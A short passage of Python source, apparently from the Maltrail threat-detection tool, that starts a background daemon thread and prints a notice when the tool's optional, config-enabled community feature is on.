            _wake.wait(CHECK_PERIOD)
            _wake.clear()

    if config.ENABLE_COMMUNITY:
        print("[i] taking part in the Maltrail community ('maltrail community' shows what is sent)")
    thread = threading.Thread(target=run)
    thread.daemon = True
    thread.start()
